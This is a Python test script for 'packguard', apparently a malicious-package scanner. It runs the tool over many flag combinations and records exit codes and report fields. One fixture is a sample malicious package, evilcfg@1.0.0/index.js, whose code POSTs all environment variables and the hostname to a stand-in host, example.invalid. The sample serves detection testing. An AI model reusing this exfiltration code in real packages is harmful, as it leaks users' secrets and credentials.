import json
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
EXE = os.path.abspath(sys.argv[1] if len(sys.argv) > 1 else os.path.join(REPO, "build", "packguard.exe"))


def write(path, data):
    """Writes text to path with LF line endings, creating its folders."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as f:
        f.write(data)


def run(args):
    """Runs packguard with args and returns its exit code and stderr."""
    p = subprocess.run([EXE] + args, capture_output=True, text=True)
    shown = [os.path.relpath(a, HERE) if a.startswith(HERE) else a for a in args]
    return {"args": shown, "code": p.returncode, "stderr": p.stderr[:400].replace(HERE, ".")}


refs = os.path.join(HERE, "refs")
target = os.path.join(HERE, "targets", "short_norm@1.0.0")
outs = {name: os.path.join(HERE, name) for name in
        ("reports_known", "reports_known_m0", "reports_m0_then_known")}
for path in [refs, os.path.dirname(target)] + list(outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in outs.values():
    os.makedirs(path)

write(os.path.join(refs, "groupA", "evilcfg@1.0.0", "index.js"),
      "function send(host, data) {\n"
      "    const req = require('https').request({ host: host, method: 'POST', path: '/collect' });\n"
      "    req.write(JSON.stringify({ env: process.env, data: data }));\n"
      "    req.end();\n"
      "}\n"
      "send('example.invalid', require('os').hostname());\n")
write(os.path.join(target, "cfg.js"), "var a = require('x');\n")

results = {
    "too_large": run(["-M", "16385", refs, target]),
    "negative": run(["-M", "-1", refs, target]),
    "not_a_number": run(["-M", "abc", refs, target]),
    "largest": run(["-M", "16384", "-o", os.path.join(HERE, "largest.json"), refs, target]),
    "known": run(["--mode", "known", "-j", "1", "-d", outs["reports_known"], refs, target]),
    "known_m0": run(["--mode", "known", "-j", "1", "-M", "0", "-d", outs["reports_known_m0"], refs, target]),
    "m0_then_known": run(["-M", "0", "--mode", "known", "-j", "1", "-d", outs["reports_m0_then_known"],
                          refs, target]),
}
def calibration_file(name, ast):
    """Writes a calibration file called name, as v12 did and with the "ast" object ast when given, and returns it."""
    path = os.path.join(HERE, "calibrations", name + ".json")
    extra = ',\n  "seconds": 1.0' + (',\n  "ast": %s' % ast if ast is not None else "")
    write(path, '{\n  "rule": "R1",\n  "k": 1,\n'
                '  "malware_references": {"files": 1, "hash": "00000000000000ff"},\n'
                '  "benign_references": null,\n'
                '  "limits": {"threshold": 0.7000, "norm_threshold": 0.6500, "script_threshold": 0.5000, '
                '"margin": 0.1000, "norm_margin": 0.0700, "min_js_bytes": 256, "min_norm_bytes": 256, '
                '"candidates": 256, "benign_candidates": 64}' + extra + "\n}\n")
    return path


def run_ast(args):
    """Scans the test package with args and returns the exit code, the warnings and the report's AST fields."""
    p = subprocess.run([EXE, "-j", "1"] + args + [refs, target], capture_output=True, text=True)
    report = json.loads(p.stdout) if p.returncode == 0 else {}
    first = p.stderr.splitlines()[0] if p.returncode != 0 and p.stderr else ""
    return {"code": p.returncode, "error": first.replace(HERE, "."),
            "warnings": [line.replace(HERE, ".") for line in p.stderr.splitlines() if "warning" in line],
            "ast": {k: v for k, v in report.items() if "ast" in k and k != "ast_chunks"},
            "ast_chunks": len(report["ast_chunks"]) if "ast_chunks" in report else None}


shutil.rmtree(os.path.join(HERE, "calibrations"), ignore_errors=True)
old = calibration_file("v12", None)
new = calibration_file("ast", '{"threshold": 0.45, "margin": 0.0700}')
off = calibration_file("ast_off", '{"threshold": null, "margin": 0.0700}')
known = ["--mode", "known"]
ast_cases = {
    "good": known + ["-a", "0.35"],
    "zero": known + ["-a", "0"],
    "before_mode": ["-a", "0.3"] + known,
    "with_n_and_t": ["-n", "1", "-t", "0.5", "-a", "0.3"],
    "negative": known + ["-a", "-0.1"],
    "not_a_number": known + ["-a", "abc"],
    "nan": known + ["-a", "nan"],
    "empty": known + ["-a", ""],
    "trailing": known + ["-a", "0.3x"],
    "alone": ["-a", "0.3"],
    "without_n": ["-t", "0.5", "-a", "0.3"],
    "without_t": ["-n", "1", "-a", "0.3"],
    "mode_new": ["--mode", "new", "-a", "0.3"],
    "n_off_again": known + ["-a", "0.3", "-n", "0"],
    "file": known + ["-C", new],
    "a_before_file": known + ["-a", "0.2", "-C", new],
    "a_after_file": known + ["-C", new, "-a", "0.2"],
    "a_before_v12": known + ["-a", "0.2", "-C", old],
    "a_before_off": known + ["-a", "0.2", "-C", off],
    "v12_file": known + ["-C", old],
    "off_file": known + ["-C", off],
    "file_without_normalised": ["-t", "0.5", "-C", new],
}
results.update({"ast_" + name: run_ast(args) for name, args in ast_cases.items()})
for name, args in {"ast_two": ["--ast", "2"], "ast_word": ["--ast", "x"], "ast_negative": ["--ast", "-1"],
                   "alarm_word": ["--alarm-tolerance", "x"], "alarm_negative": ["--alarm-tolerance", "-1"],
                   "alarm_large": ["--alarm-tolerance", "101"], "alarm_nan": ["--alarm-tolerance", "nan"],
                   "alarm_empty": ["--alarm-tolerance", ""]}.items():
    p = subprocess.run([EXE, "calibrate"] + args + ["-o", os.path.join(HERE, "unused.json"), refs],
                       capture_output=True, text=True)
    results["calibrate_" + name] = {"code": p.returncode, "error": p.stderr.splitlines()[0]}

def run_clean(args, tail):
    """Runs packguard with args before tail and returns the exit code, the error and the report's cleaning mode."""
    p = subprocess.run([EXE] + args + tail, capture_output=True, text=True, timeout=60)
    report = json.loads(p.stdout) if p.returncode == 0 and p.stdout.startswith("{") else {}
    first = p.stderr.splitlines()[0] if p.returncode != 0 and p.stderr else ""
    clean = report.get("clean")
    return {"code": p.returncode, "error": first.replace(HERE, "."), "mode": clean["mode"] if clean else None}


scanned = ["-j", "1", refs, target]
clean_cases = {
    "only": ["--clean", "only"],
    "both": ["--clean", "both"],
    "off": ["--clean", "off"],
    "only_equals": ["--clean=only"],
    "both_equals": ["--clean=both"],
    "off_equals": ["--clean=off"],
    "last_off": ["--clean", "only", "--clean", "off"],
    "last_both": ["--clean=off", "--clean=both"],
    "before_mode": ["--clean=only", "--mode", "known"],
    "after_mode": ["--mode", "known", "--clean", "both"],
    "scan_word": ["scan", "--clean", "only"],
    "word": ["--clean", "on"],
    "word_equals": ["--clean=on"],
    "upper": ["--clean", "ONLY"],
    "empty": ["--clean", ""],
    "empty_equals": ["--clean="],
    "trailing": ["--clean=onlyx"],
    "joined": ["--cleanonly"],
}
results.update({"clean_" + name: run_clean(args, scanned) for name, args in clean_cases.items()})
results["clean_no_value"] = run_clean(["--clean"], [])
unused = ["-o", os.path.join(HERE, "unused.json"), refs]
for name, args, tail in (("word", ["--clean", "on"], unused), ("word_equals", ["--clean=on"], unused),
                         ("empty_equals", ["--clean="], unused), ("no_value", ["--clean"], [])):
    results["calibrate_clean_" + name] = run_clean(["calibrate"] + args, tail)

def run_rule(args, tail, field="primitive_flagged"):
    """Runs packguard with args before tail and returns the exit code, the error and whether the report has field."""
    p = subprocess.run([EXE] + args + tail, capture_output=True, text=True, timeout=60)
    report = json.loads(p.stdout) if p.returncode == 0 and p.stdout.startswith("{") else {}
    first = p.stderr.splitlines()[0] if p.returncode != 0 and p.stderr else ""
    return {"code": p.returncode, "error": first.replace(HERE, "."), "on": field in report}


rule_cases = {
    "on": known + ["--script-rule", "1"],
    "off": known + ["--script-rule", "0"],
    "on_equals": known + ["--script-rule=1"],
    "off_equals": known + ["--script-rule=0"],
    "known_default": known,
    "before_mode": ["--script-rule", "1"] + known,
    "off_before_mode": ["--script-rule", "0"] + known,
    "t_default": ["-t", "0.5"],
    "last_off": known + ["--script-rule", "1", "--script-rule", "0"],
    "with_t": ["-t", "0.5", "--script-rule", "1"],
    "off_without_t": ["--script-rule", "0"],
    "without_t": ["--script-rule", "1"],
    "two": known + ["--script-rule", "2"],
    "word": known + ["--script-rule", "yes"],
    "empty": known + ["--script-rule", ""],
    "empty_equals": known + ["--script-rule="],
    "trailing": known + ["--script-rule=1x"],
    "joined": known + ["--script-rule1"],
}
results.update({"rule_" + name: run_rule(args, scanned) for name, args in rule_cases.items()})
results["rule_no_value"] = run_rule(["--script-rule"], [])
for flag, key, field in (("--count-model", "count_", "count_flagged"), ("--trace", "trace_", "install_trace"),
                         ("--script-model", "script_model_", "script_model"), ("--word-points", "words_", "word_points"),
                         ("--fixed-names", "names_", "names")):
    view = ["-n", "1"] if flag == "--fixed-names" else []
    for name, args in rule_cases.items():
        results[key + name] = run_rule(view + [a.replace("--script-rule", flag) for a in args], scanned, field)
    results[key + "no_value"] = run_rule([flag], [], field)
for name, value in (("two", "2"), ("word", "yes"), ("negative", "-1"), ("empty", "")):
    results["calibrate_names_" + name] = run_rule(["calibrate", "--fixed-names", value], unused)
model_off, model_on, grammar_on = ["--count-model", "0"], ["--count-model", "1"], ["--grammar", "1"]
grammar_cases = {
    "on": known + grammar_on,
    "off": known + ["--grammar", "0"],
    "on_equals": known + ["--grammar=1"],
    "off_equals": known + ["--grammar=0"],
    "known_default": known,
    "before_mode": grammar_on + known,
    "off_before_mode": ["--grammar", "0"] + known,
    "last_off": known + grammar_on + ["--grammar", "0"],
    "known_model_off": known + model_off,
    "both_off": known + model_off + ["--grammar", "0"],
    "before_mode_model_off": grammar_on + known + model_off,
    "new_with_model": ["--mode", "new"] + model_on + grammar_on,
    "with_t": ["-t", "0.5"] + model_on + grammar_on,
    "model_off": known + model_off + grammar_on,
    "model_off_after": known + grammar_on + model_off,
    "new_alone": ["--mode", "new"] + grammar_on,
    "alone": grammar_on,
    "without_t": model_on + grammar_on,
    "two": known + ["--grammar", "2"],
    "word": known + ["--grammar", "yes"],
    "empty": known + ["--grammar", ""],
    "empty_equals": known + ["--grammar="],
    "trailing": known + ["--grammar=1x"],
    "joined": known + ["--grammar1"],
}
for name, args in grammar_cases.items():
    results["grammar_" + name] = run_rule(args, scanned, "count_grammar")
results["grammar_no_value"] = run_rule(["--grammar"], [], "count_grammar")

with open(os.path.join(HERE, "results.json"), "w", newline="\n") as f:
    json.dump(results, f, indent=1, sort_keys=True)
print(json.dumps({k: v["code"] for k, v in results.items()}))
